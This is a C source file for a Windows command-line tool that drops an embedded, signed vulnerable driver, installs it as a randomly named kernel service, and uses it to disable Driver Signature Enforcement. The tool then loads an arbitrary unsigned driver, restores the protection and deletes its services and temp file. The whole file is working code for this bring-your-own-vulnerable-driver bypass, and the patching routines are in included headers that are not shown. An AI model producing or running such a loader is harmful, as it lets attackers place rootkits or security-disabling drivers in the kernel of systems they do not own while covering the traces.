// DseLoader - temporarily disables DSE (via a signed vulnerable driver) to load
// an unsigned / test-signed kernel driver, then restores the original callback.
//
//   DseLoader.exe <driver.sys> [service-type]   create a random service, start it, delete it
//   DseLoader.exe --svc <service-name>          `sc start` an existing service (driver keeps running)
//
// Requires Administrator and (first run) internet access to fetch ntoskrnl.pdb.

#include <windows.h>
#include <shlobj.h>
#include <stdio.h>
#include <stdlib.h>

#include "Driver/DriverCall.hpp"
#include "Driver/ufudev.hpp"

#include "DseTool.hpp"

static INT RunCmd(CONST CHAR* fmt, ...) {
    CHAR cmd[MAX_PATH * 2 + 64];
    va_list args;
    va_start(args, fmt);
    vsprintf_s(cmd, sizeof(cmd), fmt, args);
    va_end(args);
    printf("> %s\n", cmd);
    return system(cmd);
}

INT main(INT argc, CHAR* argv[]) {
    BOOL svcMode = FALSE;
    CHAR svcTarget[64] = { 0 };
    CONST CHAR* svcType = "kernel";

    if (argc < 2 || !argv[1][0]) {
        printf("usage: %s <driver.sys> [type= kernel|filesys]\n", argv[0]);
        printf("       %s --svc <service-name>\n", argv[0]);
        return 1;
    }
    if (strcmp(argv[1], "--svc") == 0) {
        if (argc < 3 || !argv[2][0]) {
            printf("[-] --svc needs a service name\n");
            return 1;
        }
        svcMode = TRUE;
        lstrcpynA(svcTarget, argv[2], sizeof(svcTarget));
    }
    if (!IsUserAnAdmin()) {
        printf("[-] administrator rights required\n");
        return 1;
    }

    CHAR drvPath[MAX_PATH] = { 0 };
    if (!svcMode) {
        DWORD drvPathLen = GetFullPathNameA(argv[1], MAX_PATH, drvPath, NULL);
        if (!drvPathLen || drvPathLen >= MAX_PATH) {
            printf("[-] invalid driver path\n");
            return 1;
        }
        if (argc > 2 && argv[2][0]) svcType = argv[2];
        printf("[*] target driver: %s (type=%s)\n", drvPath, svcType);
    } else {
        printf("[*] target service: %s\n", svcTarget);
    }

    CHAR tmpDir[MAX_PATH];
    if (!GetTempPathA(MAX_PATH, tmpDir)) {
        printf("[-] GetTempPath failed\n");
        return 1;
    }

    CHAR dsePath[MAX_PATH + 32];
    sprintf_s(dsePath, sizeof(dsePath), "%s%X%llX.sys", tmpDir, GetCurrentProcessId(), GetTickCount64());
    printf("[*] writing embedded driver: %s\n", dsePath);

    CHAR dseSvcName[32];
    CHAR drvSvcName[32];
    HANDLE hDev = INVALID_HANDLE_VALUE;
    BOOL dseSvcCreated = FALSE;
    BOOL dseStarted = FALSE;
    BOOL dseDisabled = FALSE;
    BOOL drvSvcCreated = FALSE;
    BOOL failed = FALSE;

    HANDLE hDse = CreateFileA(dsePath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    DWORD written = 0;
    BOOL writeOk = FALSE;
    if (hDse == INVALID_HANDLE_VALUE) {
        printf("[-] cannot create temp driver file\n");
        failed = TRUE;
        goto cleanup;
    }
    writeOk = WriteFile(hDse, Ufudev64Sys, (DWORD)sizeof(Ufudev64Sys), &written, NULL) && written == (DWORD)sizeof(Ufudev64Sys);
    CloseHandle(hDse);
    if (!writeOk) {
        printf("[-] cannot write embedded driver\n");
        failed = TRUE;
        goto cleanup;
    }

    sprintf_s(dseSvcName, sizeof(dseSvcName), "d%X%llX", GetCurrentProcessId(), GetTickCount64());
    printf("[*] installing vulnerable driver service: %s\n", dseSvcName);
    if (RunCmd("sc create %s type= kernel binPath= \"\\??\\%s\"", dseSvcName, dsePath) != 0) {
        printf("[-] sc create (vuln driver) failed\n");
        failed = TRUE;
        goto cleanup;
    }
    dseSvcCreated = TRUE;

    if (RunCmd("sc start %s", dseSvcName) != 0) {
        printf("[-] sc start (vuln driver) failed\n");
        failed = TRUE;
        goto cleanup;
    }
    dseStarted = TRUE;
    printf("[+] vulnerable driver started\n");

    if (!CorOpenDevice(&hDev)) {
        printf("[-] cannot open UFU device\n");
        failed = TRUE;
        goto cleanup;
    }
    printf("[+] UFU device opened\n");

    printf("[*] disabling DSE\n");
    if (!DisableDSE(hDev)) {
        printf("[-] DisableDSE failed\n");
        failed = TRUE;
        goto cleanup;
    }
    dseDisabled = TRUE;
    printf("[+] DSE disabled\n");

    if (svcMode) {
        INT rc = RunCmd("sc start %s", svcTarget);
        if (rc != 0) {
            printf("[-] sc start %s failed (rc=%d)\n", svcTarget, rc);
            failed = TRUE;
        } else {
            printf("[+] service %s started\n", svcTarget);
        }
    } else {
        sprintf_s(drvSvcName, sizeof(drvSvcName), "r%X%llX", GetCurrentProcessId(), GetTickCount64());
        printf("[*] installing target driver service: %s\n", drvSvcName);
        if (RunCmd("sc create %s type= %s binPath= \"\\??\\%s\"", drvSvcName, svcType, drvPath) != 0) {
            printf("[-] sc create (target driver) failed\n");
            failed = TRUE;
            goto cleanup;
        }
        drvSvcCreated = TRUE;

        INT rc = RunCmd("sc start %s", drvSvcName);
        RunCmd("sc delete %s", drvSvcName);
        drvSvcCreated = FALSE;
        if (rc != 0) {
            printf("[-] sc start (target driver) failed (rc=%d)\n", rc);
            failed = TRUE;
        } else {
            printf("[+] target driver loaded\n");
        }
    }

cleanup:
    if (drvSvcCreated) RunCmd("sc delete %s", drvSvcName);
    if (dseDisabled) {
        printf("[*] restoring DSE\n");
        if (RestoreDSE(hDev)) printf("[+] DSE restored\n");
        else { printf("[-] RestoreDSE failed\n"); failed = TRUE; }
    }
    if (hDev != INVALID_HANDLE_VALUE) CorCloseDevice(&hDev);
    if (dseStarted) RunCmd("sc stop %s", dseSvcName);
    if (dseSvcCreated) RunCmd("sc delete %s", dseSvcName);
    DeleteFileA(dsePath);

    if (!failed) printf("[+] done\n");
    return failed ? 1 : 0;
}
